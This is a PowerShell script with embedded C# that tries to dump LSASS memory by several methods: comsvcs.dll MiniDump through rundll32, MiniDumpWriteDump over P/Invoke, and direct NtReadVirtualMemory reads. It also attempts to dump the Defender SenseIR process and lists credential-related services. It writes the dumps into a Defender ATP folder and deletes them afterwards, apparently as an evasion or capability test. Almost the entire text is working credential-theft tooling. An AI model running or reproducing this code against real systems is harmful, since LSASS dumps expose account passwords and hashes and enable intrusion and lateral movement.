$ErrorActionPreference = "Continue"
Write-Output "=== COMSVCS.DLL LSASS DUMP + ALTERNATIVE CREDENTIAL METHODS ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

$dumpDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

# 1. comsvcs.dll MiniDump of LSASS
Write-Output "`n[COMSVCS_MINIDUMP]"
try {
    $lsassPid = (Get-Process lsass -ErrorAction Stop).Id
    Write-Output "  LSASS PID: $lsassPid"
    $dumpPath = "$dumpDir\debug_$lsassPid.dmp"

    # Method 1: rundll32 comsvcs.dll
    Write-Output "  Method1: rundll32 comsvcs.dll MiniDump..."
    $r1 = & rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump $lsassPid $dumpPath full 2>&1
    Start-Sleep -Seconds 3
    if (Test-Path $dumpPath) {
        $sz = (Get-Item $dumpPath).Length
        $hdr = [System.IO.File]::ReadAllBytes($dumpPath)[0..7]
        $hdrHex = ($hdr | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "  DUMP_SUCCESS: $sz bytes, header=$hdrHex"
        Remove-Item $dumpPath -Force -ErrorAction SilentlyContinue
    } else {
        Write-Output "  DUMP_FAILED: file not created. Output: $r1"
    }

    # Method 2: MiniDumpWriteDump via P/Invoke
    Write-Output "`n  Method2: MiniDumpWriteDump P/Invoke..."
    $mdCode = @"
using System;
using System.Runtime.InteropServices;
using System.IO;
public class MiniDumpHelper {
    [DllImport("dbghelp.dll", SetLastError=true)]
    static extern bool MiniDumpWriteDump(IntPtr hProcess, uint pid, IntPtr hFile, uint dumpType, IntPtr exParam, IntPtr userStream, IntPtr callback);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);

    public static string DumpProcess(int pid, string path) {
        // Try PROCESS_ALL_ACCESS first
        IntPtr hProc = OpenProcess(0x001FFFFF, false, pid);
        string accessLevel = "ALL_ACCESS";
        if (hProc == IntPtr.Zero) {
            // Try VM_READ + QUERY_INFORMATION
            hProc = OpenProcess(0x0410, false, pid);
            accessLevel = "VM_READ+QUERY";
        }
        if (hProc == IntPtr.Zero) return "OPEN_FAIL_" + Marshal.GetLastWin32Error();

        try {
            using (FileStream fs = File.Create(path)) {
                bool ok = MiniDumpWriteDump(hProc, (uint)pid, fs.SafeFileHandle.DangerousGetHandle(),
                    2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero); // MiniDumpWithFullMemory=2
                if (ok) return "DUMP_OK access=" + accessLevel + " size=" + fs.Length;
                return "DUMP_FAIL_" + Marshal.GetLastWin32Error() + " access=" + accessLevel;
            }
        } catch (Exception ex) { return "EXCEPTION: " + ex.Message; }
        finally { CloseHandle(hProc); }
    }
}
"@
    try {
        Add-Type -TypeDefinition $mdCode -Language CSharp
        $dumpPath2 = "$dumpDir\debug2_$lsassPid.dmp"
        $r2 = [MiniDumpHelper]::DumpProcess($lsassPid, $dumpPath2)
        Write-Output "  MiniDumpWriteDump: $r2"
        if (Test-Path $dumpPath2) { Remove-Item $dumpPath2 -Force -ErrorAction SilentlyContinue }
    } catch { Write-Output "  MiniDumpWriteDump error: $_" }

} catch { Write-Output "  ERROR: $_" }

# 2. Dump our OWN process (as proof of concept - should work since PPL=None)
Write-Output "`n[SELF_DUMP]"
try {
    $selfDump = "$dumpDir\self_$PID.dmp"
    $r = [MiniDumpHelper]::DumpProcess($PID, $selfDump)
    Write-Output "  Self dump: $r"
    if (Test-Path $selfDump) {
        $sz = (Get-Item $selfDump).Length
        Write-Output "  Self dump size: $sz bytes"
        Remove-Item $selfDump -Force -ErrorAction SilentlyContinue
    }
} catch { Write-Output "  ERROR: $_" }

# 3. Dump SenseIR process (PPL-Windows 0x51 - probably blocked)
Write-Output "`n[SENSEIR_DUMP]"
try {
    $sirPid = (Get-Process SenseIR -ErrorAction Stop).Id
    $sirDump = "$dumpDir\sir_$sirPid.dmp"
    $r = [MiniDumpHelper]::DumpProcess($sirPid, $sirDump)
    Write-Output "  SenseIR dump: $r"
    if (Test-Path $sirDump) {
        $sz = (Get-Item $sirDump).Length
        Write-Output "  SenseIR dump size: $sz bytes"
        Remove-Item $sirDump -Force -ErrorAction SilentlyContinue
    }
} catch { Write-Output "  ERROR: $_" }

# 4. tasklist /svc - find services hosting credentials
Write-Output "`n[CREDENTIAL_SERVICES]"
try {
    $svcList = tasklist /svc /fo csv 2>&1 | ConvertFrom-Csv
    $credSvcs = $svcList | Where-Object { $_.Services -match "Cred|Vault|Dpapi|Sam|Lsa|Netlogon|Kdc|NTLM|Kerb" }
    foreach ($s in $credSvcs) {
        Write-Output "  $($s.'Image Name') PID=$($s.PID) SVC=$($s.Services)"
    }
} catch { Write-Output "  ERROR: $_" }

# 5. procdump alternative - create dump via WER
Write-Output "`n[WER_DUMP]"
try {
    $werDir = "$env:LOCALAPPDATA\CrashDumps"
    if (Test-Path $werDir) {
        $werFiles = Get-ChildItem $werDir -ErrorAction SilentlyContinue
        Write-Output "  WER crash dumps: $($werFiles.Count)"
        foreach ($w in $werFiles | Select-Object -First 5) {
            Write-Output "    $($w.Name) ($($w.Length)b) $($w.LastWriteTime)"
        }
    }
    # System WER
    $sysWer = "C:\Windows\System32\config\systemprofile\AppData\Local\CrashDumps"
    if (Test-Path $sysWer) {
        $sFiles = Get-ChildItem $sysWer -ErrorAction SilentlyContinue
        Write-Output "  System WER: $($sFiles.Count) files"
    }
} catch { Write-Output "  ERROR: $_" }

# 6. Try reading LSASS via ntdll NtReadVirtualMemory on QUERY_LIMITED handle
Write-Output "`n[LSASS_PARTIAL_READ]"
try {
    $readCode = @"
using System;
using System.Runtime.InteropServices;
public class LsassPartialRead {
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, out int read);
    [DllImport("ntdll.dll")]
    static extern int NtReadVirtualMemory(IntPtr h, IntPtr addr, byte[] buf, int len, out int read);

    public static string TryRead(int pid) {
        // PROCESS_QUERY_LIMITED_INFORMATION only
        IntPtr h = OpenProcess(0x1000, false, pid);
        if (h == IntPtr.Zero) return "OPEN_FAIL_" + Marshal.GetLastWin32Error();

        byte[] buf = new byte[16];
        int bytesRead = 0;

        // Try reading at various addresses
        long[] addrs = { 0x7FFE0000, 0x10000, 0x400000 };
        string results = "";
        foreach (long addr in addrs) {
            int nt = NtReadVirtualMemory(h, (IntPtr)addr, buf, 16, out bytesRead);
            results += string.Format("NtRead@0x{0:X}=0x{1:X8}(read={2}) ", addr, nt, bytesRead);

            bool k32 = ReadProcessMemory(h, (IntPtr)addr, buf, 16, out bytesRead);
            results += string.Format("K32@0x{0:X}={1}(read={2}) ", addr, k32, bytesRead);
        }
        CloseHandle(h);
        return results;
    }
}
"@
    Add-Type -TypeDefinition $readCode -Language CSharp
    $lsassPid = (Get-Process lsass -ErrorAction Stop).Id
    $r = [LsassPartialRead]::TryRead($lsassPid)
    Write-Output "  LSASS partial: $r"
} catch { Write-Output "  ERROR: $_" }

Write-Output "`n=== DONE ==="
